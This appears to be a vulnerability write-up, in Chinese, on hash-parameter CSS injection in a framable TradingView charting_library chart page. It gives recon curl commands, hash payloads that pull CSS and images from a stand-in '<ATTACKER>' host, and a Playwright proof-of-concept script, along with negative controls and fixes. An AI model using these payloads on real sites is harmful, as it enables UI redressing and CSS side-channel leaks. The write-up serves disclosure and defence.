# TradingView charting_library 图表页 hash 参数 CSS 注入 + 任意站点可嵌入

## 0. 结论速览

| 项 | 结果 |
|---|---|
| 入口 | `https://<TARGET>/charting_library/static/en-tv-chart.<hash>.html` |
| 可嵌入 | 是（无 `X-Frame-Options`、无 `Content-Security-Policy`） |
| 注入点 | `location.hash` 的 `customCSS`（<link rel=stylesheet href>）与 `loading_screen`（拼进 `element.style`） |
| 跨源利用前置 | `uid` 必须是跨源 Window 白名单属性名：`window` 或 `length` |
| 危害 | 目标源内的任意 CSS：UI 伪装/redress、带目标 Referer 的外连、CSS 属性选择器侧信道 |
| 非危害 | 无 JS 执行（`javascript:` 不跑、属性逃逸是字面值）、读不到跨源会话数据 |
| 严重度 | low |

## 1. 前置侦察（只发 1 个 GET）

```bash
curl -sS -D - -o /dev/null "https://<TARGET>/charting_library/static/en-tv-chart.<hash>.html"
```

判据：
- `HTTP/2 200`，`content-type: text/html`
- 响应头**没有** `x-frame-options`
- 响应头**没有** `content-security-policy`（尤其没有 `frame-ancestors`）
- 常见伴生头：`server: cloudflare`、`cf-cache-status: DYNAMIC`

取源码并定位 sink：

```bash
curl -sS "https://<TARGET>/charting_library/static/en-tv-chart.<hash>.html" -o tv.html
grep -nE "window\.parent\[|addCustomCSSFile|customCSS|loading_screen|loadingIndicatorElement\.style" tv.html
```

该构建里的关键内联代码（原样摘录，用于对照）：

```js
var additionalSettingsObject = window.parent[result.uid];
for (var p in additionalSettingsObject) { /* 套用父页配置 */ }

window.addCustomCSSFile = function (href) {
    var link = document.createElement('link');
    link.setAttribute('type', 'text/css');
    link.setAttribute('rel', 'stylesheet');
    link.setAttribute('href', href);
    document.body.appendChild(link);
};
if (!!urlParams.customCSS) { window.addCustomCSSFile(urlParams.customCSS); }

loadingIndicatorElement.style = 'background-color: ' + loadingScreenParams.backgroundColor;
```

hash 解码函数（注意它会剥标签，阻断 `<style>` 之类的注入思路）：

```js
decodeURIComponent(s).replace(/<\/?[^>]+(>|$)/g, '')
```

## 2. 关键点：为什么必须 uid=window

脚本在应用 `customCSS` 之前会先读 `window.parent[result.uid]`。当页面被**跨源**第三方 iframe 嵌入时：

- `uid=zzq1` → `window.parent['zzq1']` 触发跨源读取 → 抛
  `SecurityError: Blocked a frame with origin "https://<TARGET>" from accessing a cross-origin frame`
  → 整段脚本中断，`window.urlParams` 为 `null`，页面只保留默认 `library.css`。**这是阴性对照，容易被误读成"无漏洞"。**
- `uid=window`（或 `uid=length`）→ 属于跨源 Window 白名单可访问属性，读取成功，解析继续，后面的 `customCSS` / `loading_screen` 分支才执行。

## 3. Payload

```text
#uid=window&customCSS=data:text/css,body{background:rgb(1,2,3) !important}
#uid=window&customCSS=https://<ATTACKER>/x.css
#uid=window&loading_screen={"backgroundColor":"red;background-image:url(https://<ATTACKER>/bg.png)"}
```

实际投递时整段 hash 需 URL 编码（`,`→`%2C`，`:`→`%3A`，`/`→`%2F`，`{`→`%7B`，空格→`%20`）。

- 第 1 条：纯 data URL，不依赖外部服务器，用于确认"CSS 真的生效"。
- 第 2 条：外部样式表，用于确认"能从目标源发起带 Referer 的请求"，也是 CSS 侧信道（属性选择器逐字符探测）的载体。
- 第 3 条：第二个 sink（`style` 字符串拼接），`background-color: red; background-image: url(...)` 直接吞入 CSS，同样触发外部请求。

## 4. 复现脚本（Playwright / Chromium）

```python
#!/usr/bin/env python3
"""TradingView charting_library en-tv-chart.html hash CSS 注入复现。
用法: python tv_charting_library_css_inject_poc.py https://<TARGET> <chart-html-path>
"""
import http.server, socketserver, threading, sys, json, functools
from playwright.sync_api import sync_playwright

TARGET = sys.argv[1].rstrip("/")
CHART  = sys.argv[2] if len(sys.argv) > 2 else "/charting_library/static/en-tv-chart.8562c7b8f7bdb50c1f5d.html"
DOC    = TARGET + CHART
PORT   = 19001

ATTACKER_HTML = """<!doctype html><meta charset=utf-8><title>attacker</title>
<iframe id=f width=900 height=600 src="__SRC__"></iframe>
"""

def serve():
    html = ATTACKER_HTML.replace("__SRC__", DOC)
    handler = functools.partial(http.server.SimpleHTTPRequestHandler, directory=".")
    # 简化：用内存 handler 直接返回上面这段 HTML
    class H(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            body = html.encode()
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
        def log_message(self, *a): pass
    socketserver.TCPServer.allow_reuse_address = True
    srv = socketserver.TCPServer(("127.0.0.1", PORT), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv

def u(s):
    from urllib.parse import quote
    return quote(s, safe="")

CASES = {
  "data_url":  "#uid=window&customCSS=" + u("data:text/css,body{background:rgb(1,2,3) !important}"),
  "ext_css":   "#uid=window&customCSS=" + u("https://<ATTACKER>/x.css"),
  "style_str": "#uid=window&loading_screen=" + u('{"backgroundColor":"red;background-image:url(https://<ATTACKER>/bg.png)"}'),
  "neg_uid":   "#uid=zzq1&customCSS=" + u("https://<ATTACKER>/x.css"),
  "neg_js":    "#uid=window&customCSS=" + u("javascript:window.__pwn=1"),
}

with sync_playwright() as p:
    b = p.chromium.launch()
    serve()
    for name, frag in CASES.items():
        pg = b.new_page()
        reqs, errs = [], []
        pg.on("request", lambda r: reqs.append((r.url, r.headers.get("referer"))))
        pg.on("console", lambda m: errs.append(m.text))
        pg.goto(f"http://127.0.0.1:{PORT}/?{name}" + frag)  # 真实场景请改 URL 模板
        pg.wait_for_timeout(3000)
        fr = pg.frames[1] if len(pg.frames) > 1 else None
        out = {"case": name}
        if fr:
            out["bg"] = fr.evaluate("getComputedStyle(document.body).backgroundColor")
            out["sheets"] = fr.evaluate("[...document.styleSheets].map(s=>s.href||'inline/data')")
            out["pwn"] = fr.evaluate("window.__pwn === undefined ? null : window.__pwn")
        out["errs"] = [e for e in errs if "cross-origin" in e or "SecurityError" in e]
        out["reqs"] = [x for x in reqs if "<ATTACKER>" in x[0]]
        print(json.dumps(out, ensure_ascii=False))
    b.close()
```

> 注：`serve()` 只是把含 iframe 的攻击者页放到 `http://127.0.0.1:19001/`；换 hash 时要让页面重新加载 iframe（改 `src` 或 `location.reload`），单纯改父页 hash 不会重解析。

## 5. 判据（逐条）

1. **可嵌入**：`curl -D -` 无 `x-frame-options` / 无 CSP。
2. **CSS 生效**：iframe 内 `getComputedStyle(document.body).backgroundColor === "rgb(1, 2, 3)"`（该构建默认是 `rgb(224, 227, 235)`），且 `document.styleSheets` 里出现该 `data:` 表。
3. **外部表被真的加载**：网络面板/服务端日志出现 `GET https://<ATTACKER>/x.css`，`Referer: https://<TARGET>/`，类型 `stylesheet`。
4. **第二 sink**：`GET https://<ATTACKER>/bg.png` 且 `Referer: https://<TARGET>/`。
5. **阴性对照必须同时做**：
   - `uid=zzq1` → SecurityError、`urlParams=null`、只有默认样式表；
   - `customCSS=javascript:window.__pwn=1` → `window.__pwn` 恒 `null`；
   - `customCSS=x' onload='window.__pwn=1' >` → `link.getAttribute('href')` 是字面字符串，被当相对 URL 解析（`/charting_library/static/x'%20onload=…`），无 HTML 解析。

## 6. 危害边界（写报告时别夸大）

- 是**同源 CSS 注入**，不是 XSS：`<link href>` 与 `style` 字符串都是 CSS 上下文。
- 可做：目标域内 UI 伪装 / 覆盖登录框与确认按钮（点击劫持型 redress）、利用 `url()` 把 `Referer: https://<TARGET>/` 带到攻击者侧、CSS 属性选择器逐字符侧信道（对页面内可预测 attribute 值）。
- 不可做：执行 JS、读 cookie/localStorage、读跨源父页数据（`uid=window` 只拿到 WindowProxy，读不到内容）。
- 上游 TradingView 是否同样受影响：本条目只确认了这个构建；换目标先重复第 1 步的 header 与 grep 检查。

## 7. 修复建议

- 对 `charting_library/static/*.html` 返回 `Content-Security-Policy: frame-ancestors 'self'`（或显式允许的域名列表），并按需加 `X-Frame-Options: SAMEORIGIN`。
- 停止从 `location.hash` 接受 `customCSS` / `loading_screen`（或至少做协议与来源白名单，仅允许自身静态域名下的相对路径）。
- hash 解码后剥离标签只挡 HTML 注入，对 CSS 注入无效，不要把它当防护。
